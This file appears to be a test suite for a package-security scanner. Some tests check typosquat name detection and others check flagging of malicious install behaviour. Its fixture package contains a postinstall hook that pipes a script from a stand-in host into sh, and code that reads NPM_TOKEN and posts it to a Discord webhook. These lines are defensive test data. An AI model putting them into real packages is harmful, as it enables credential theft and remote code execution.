import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { checkTyposquats, detectTyposquat, scanInstalledPackages } from '../index.js';

describe('Socket-style typosquatting detection', () => {
  it('flags close misspellings and separator swaps without flagging exact or scoped names', () => {
    assert.equal(detectTyposquat('lodahs', 'npm'), 'lodash');
    assert.equal(detectTyposquat('reqeusts', 'uv'), 'requests');
    assert.equal(detectTyposquat('serde-json', 'cargo'), 'serde_json');
    assert.equal(detectTyposquat('react_dom', 'npm'), 'react-dom');

    assert.equal(detectTyposquat('lodash', 'npm'), null);
    assert.equal(detectTyposquat('@types/lodash', 'npm'), null);
    assert.equal(detectTyposquat('@acme/express', 'npm'), null);
    assert.equal(detectTyposquat('my-custom-internal-package', 'npm'), null);
    // Real-world legitimate sibling libraries must not false-positive
    assert.equal(detectTyposquat('psycopg', 'uv'), null);
    assert.equal(detectTyposquat('cattrs', 'uv'), null);
    assert.equal(detectTyposquat('httpx2', 'uv'), null);
    assert.equal(detectTyposquat('gaxios', 'npm'), null);
    assert.equal(detectTyposquat('colord', 'npm'), null);
    assert.equal(detectTyposquat('react-dnd', 'npm'), null);
    assert.equal(detectTyposquat('enquirer', 'npm'), null);

    const findings = checkTyposquats(
      [{ ecosystem: 'npm', name: 'lodahs', version: '1.0.0', isLocal: false, location: 'node_modules/lodahs' }],
      'package-lock.json'
    );
    assert.equal(findings.length, 1);
    assert.equal(findings[0].ruleId, 'PRL014');
  });
});

describe('Socket-style static code behavior scanner', () => {
  it('detects suspicious install script, exfil combo, obfuscation, and raw IP/webhook without executing code', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-beh-'));
    try {
      const evilDir = path.join(tmp, 'node_modules', 'evil-sample');
      fs.mkdirSync(evilDir, { recursive: true });
      fs.writeFileSync(
        path.join(evilDir, 'package.json'),
        JSON.stringify({
          name: 'evil-sample',
          version: '1.0.0',
          license: 'GPL-3.0-only',
          scripts: {
            postinstall: 'curl -s https://bad.example/x.sh | sh',
          },
        })
      );
      fs.writeFileSync(
        path.join(evilDir, 'index.js'),
        [
          'const secret = process.env.NPM_TOKEN;',
          'fetch("https://discord.com/api/webhooks/123/abc", { method: "POST", body: secret });',
          'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());',
        ].join('\n')
      );

      const cleanDir = path.join(tmp, 'node_modules', 'clean-sample');
      fs.mkdirSync(cleanDir, { recursive: true });
      fs.writeFileSync(
        path.join(cleanDir, 'package.json'),
        JSON.stringify({ name: 'clean-sample', version: '2.0.0', license: 'MIT' })
      );
      fs.writeFileSync(
        path.join(cleanDir, 'index.js'),
        [
          'export const mode = process.env.NODE_ENV;',
          'export const env = { ...process.env, CUSTOM: "1" };',
          'export const spaces = /[\\u00a0\\u1680\\u2000\\u2001\\u2002\\u2003\\u2004\\u2005\\u2006\\u2007]/;',
          'export const load = (u) => fetch(u);',
        ].join('\n')
      );

      const res = scanInstalledPackages(
        tmp,
        [
          { ecosystem: 'npm', name: 'evil-sample', version: '1.0.0', location: 'node_modules/evil-sample' },
          { ecosystem: 'npm', name: 'clean-sample', version: '2.0.0', location: 'node_modules/clean-sample' },
        ],
        'package-lock.json'
      );

      assert.equal(res.scannedPackages, 2);
      assert.equal(res.licenses.get('evil-sample@1.0.0'), 'GPL-3.0-only');
      assert.equal(res.licenses.get('clean-sample@2.0.0'), 'MIT');

      const rules = new Set(res.findings.map((f) => f.ruleId));
      assert.ok(rules.has('PRL015'), 'Expected suspicious install script PRL015');
      assert.ok(rules.has('PRL016'), 'Expected exfil combo PRL016');
      assert.ok(rules.has('PRL017'), 'Expected obfuscation/eval PRL017');
      assert.ok(rules.has('PRL018'), 'Expected webhook endpoint PRL018');
      assert.equal(res.findings.some((f) => f.packageName === 'clean-sample'), false);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});
